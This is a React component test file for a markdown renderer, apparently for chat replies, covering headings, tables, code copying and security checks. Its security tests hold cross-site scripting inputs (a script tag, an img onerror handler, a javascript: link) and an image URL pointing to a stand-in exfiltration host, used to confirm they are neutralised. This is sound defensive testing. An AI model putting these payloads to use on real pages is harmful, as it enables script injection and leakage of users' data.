import { render, screen, fireEvent, waitFor } from '@testing-library/react'
import { describe, it, expect, beforeEach } from 'vitest'
import MarkdownContent from '../MarkdownContent'
import { mockClipboard } from './helpers'

describe('MarkdownContent', () => {
  let writeText
  beforeEach(() => { writeText = mockClipboard() })

  it('renders headings, lists, emphasis and inline code', () => {
    const { container } = render(<MarkdownContent text={'# Title\n\n- one\n- two\n\n**bold** and `inline`'} />)
    expect(screen.getByText('Title')).toBeInTheDocument()
    expect(container.querySelectorAll('li')).toHaveLength(2)
    expect(container.querySelector('strong')).toHaveTextContent('bold')
    expect(container.querySelector('code')).toHaveTextContent('inline')
  })

  it('renders every heading level as h2 so reply headings never skip a level under the page h1', () => {
    const { container } = render(<MarkdownContent text={'# a\n\n### b\n\n###### c'} />)
    expect(container.querySelectorAll('h1,h3,h4,h5,h6')).toHaveLength(0)
    expect([...container.querySelectorAll('h2')].map((h) => h.textContent)).toEqual(['a', 'b', 'c'])
  })

  it('renders GFM tables inside a horizontally scrollable wrapper', () => {
    const { container } = render(<MarkdownContent text={'| a | b |\n|---|---|\n| 1 | 2 |'} />)
    const table = container.querySelector('table')
    expect(table).toBeInTheDocument()
    expect(table.parentElement.className).toContain('overflow-x-auto')
    expect(screen.getByRole('columnheader', { name: 'a' })).toBeInTheDocument()
    expect(screen.getByRole('cell', { name: '2' })).toBeInTheDocument()
  })

  it('shows the language and copies the exact code text', async () => {
    render(<MarkdownContent text={'```python\ndef add(a, b):\n    return a + b\n```'} />)
    expect(screen.getByText('python')).toBeInTheDocument()
    fireEvent.click(screen.getByRole('button', { name: /copy python code/i }))
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('def add(a, b):\n    return a + b'))
    expect(await screen.findByText('Copied')).toBeInTheDocument()
  })

  it('syntax-highlights known languages and still renders unlabeled blocks', () => {
    const { container, rerender } = render(<MarkdownContent text={'```js\nconst x = 1\n```'} />)
    expect(container.querySelector('pre code.hljs, pre code[class*="language-js"]')).toBeInTheDocument()
    expect(container.querySelector('.hljs-keyword')).toBeInTheDocument()
    rerender(<MarkdownContent text={'```\nplain text\n```'} />)
    expect(screen.getByText('text')).toBeInTheDocument()
    expect(container.querySelector('pre')).toHaveTextContent('plain text')
  })

  it('never renders raw HTML: scripts and event-handler markup stay inert text', () => {
    const { container } = render(<MarkdownContent text={'<script>window.__pwned = 1</script>\n\n<img src=x onerror="window.__pwned=1">\n\n<b>hi</b>'} />)
    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelector('b')).toBeNull()
    expect(window.__pwned).toBeUndefined()
  })

  it('blocks remote images (data-exfiltration vector) and offers a plain link instead', () => {
    const { container } = render(<MarkdownContent text={'![secret](https://evil.example/leak?d=abc)'} />)
    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText(/image blocked: secret/)).toBeInTheDocument()
    const link = screen.getByRole('link', { name: 'open link' })
    expect(link).toHaveAttribute('rel', expect.stringContaining('noopener'))
  })

  it('opens links in a new tab with noopener and strips javascript: URLs', () => {
    render(<MarkdownContent text={'[ok](https://example.com) and [bad](javascript:alert(1))'} />)
    const ok = screen.getByRole('link', { name: 'ok' })
    expect(ok).toHaveAttribute('target', '_blank')
    expect(ok.getAttribute('rel')).toMatch(/noopener/)
    expect(ok.getAttribute('rel')).toMatch(/noreferrer/)
    const bad = screen.queryByRole('link', { name: 'bad' })
    expect(bad === null || !(bad.getAttribute('href') || '').toLowerCase().startsWith('javascript')).toBe(true)
  })
})
